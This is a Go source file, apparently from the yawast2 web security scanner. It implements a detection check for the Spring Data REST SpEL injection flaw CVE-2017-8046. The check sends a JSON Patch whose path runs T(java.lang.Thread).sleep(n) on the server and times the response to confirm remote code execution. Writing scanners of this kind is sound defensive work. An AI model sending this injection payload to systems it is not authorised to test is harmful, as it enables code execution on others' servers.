package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SpringDataREST{}) }

const ruleSpringDataRESTPatch = "app.spring-data-rest.cve-2017-8046"

// SpringDataREST checks Spring Data REST for CVE-2017-8046 (before 2.6.9 and
// 3.0.1): a JSON Patch's path is turned into a SpEL expression and
// evaluated, so anyone who may PATCH a record runs code on the server.
//
// From the API's root (HAL _links to its collections), it takes a record
// of the first collections and PATCHes it a JSON Patch "test" operation
// (which compares, and never writes) whose path is
// T(java.lang.Thread).sleep(n)/<one of the record's properties>: the
// answer delayed as asked (inject.ConfirmDelay: a 0 control, the delay
// doubled) means the path ran as SpEL. The record is unchanged. A PATCH,
// so it runs at --level intrusive.
type SpringDataREST struct{}

func (SpringDataREST) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spring-data-rest",
		Name: "Spring Data REST JSON Patch SpEL injection (CVE-2017-8046)",
		Description: "On a Spring Data REST API, PATCHes a record a JSON Patch test operation (which writes nothing) whose " +
			"path runs Thread.sleep(n) as SpEL: the answer delayed as asked means anyone who may PATCH runs code.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "spring", "java", "rce", "injection"},
		Rules:         []string{ruleSpringDataRESTPatch},
	}
}

// halLinks are a HAL document's links.
type halLinks struct {
	Links    map[string]json.RawMessage              `json:"_links"`
	Embedded map[string][]map[string]json.RawMessage `json:"_embedded"`
}

func href(raw json.RawMessage) string {
	var l struct {
		Href string `json:"href"`
	}
	if json.Unmarshal(raw, &l) != nil {
		return ""
	}
	return strings.SplitN(l.Href, "{", 2)[0] // drop a URI template's parameters
}

func (SpringDataREST) Run(ctx context.Context, env *engine.Env) error {
	root, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || root.Response.StatusCode != http.StatusOK {
		return nil
	}
	var r halLinks
	if json.Unmarshal(root.Body, &r) != nil || len(r.Links) == 0 {
		return nil
	}
	names := make([]string, 0, len(r.Links))
	for n := range r.Links {
		if n != "profile" && n != "self" {
			names = append(names, n)
		}
	}
	sort.Strings(names)
	for i, n := range names {
		if i >= 3 || ctx.Err() != nil {
			break
		}
		c := href(r.Links[n])
		cu, err := url.Parse(c)
		if c == "" || err != nil || !strings.EqualFold(cu.Host, env.Target.Host) {
			continue
		}
		coll, err := env.HTTP.Get(ctx, c)
		if err != nil || coll.Response.StatusCode != http.StatusOK {
			continue
		}
		var cl halLinks
		if json.Unmarshal(coll.Body, &cl) != nil {
			continue
		}
		for _, items := range cl.Embedded {
			if len(items) == 0 {
				continue
			}
			item := items[0]
			var links map[string]json.RawMessage
			if json.Unmarshal(item["_links"], &links) != nil {
				continue
			}
			self := href(links["self"])
			prop := ""
			keys := make([]string, 0, len(item))
			for k := range item {
				keys = append(keys, k)
			}
			sort.Strings(keys)
			for _, k := range keys {
				if !strings.HasPrefix(k, "_") {
					prop = k
					break
				}
			}
			if self == "" || prop == "" {
				continue
			}
			if springDataRESTPatch(ctx, env, self, prop) {
				return nil
			}
		}
	}
	return nil
}

// springDataRESTPatch times a test operation whose path sleeps, on record.
func springDataRESTPatch(ctx context.Context, env *engine.Env, record, prop string) bool {
	var last *httpx.Exchange
	patch := func(secs int) string {
		return fmt.Sprintf(`[{"op":"test","path":"T(java.lang.Thread).sleep(%d)/%s","value":"yawast"}]`, secs*1000, prop)
	}
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPatch, record, bytes.NewReader([]byte(patch(secs))))
		if err != nil {
			return 0, err
		}
		req.Header.Set("Content-Type", "application/json-patch+json")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return false
	}
	ev := last.Evidence()
	ev.Payload = patch(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "record": record,
		"shown": fmt.Sprintf("a JSON Patch test operation (which writes nothing) whose path called Thread.sleep(n) delayed the "+
			"answer as asked (%v, with controls and the delay doubled): Spring Data REST ran the path as SpEL", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleSpringDataRESTPatch, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: record, Method: http.MethodPatch, Parameter: "path", ParameterIn: "body"}, Evidence: ev})
	return true
}
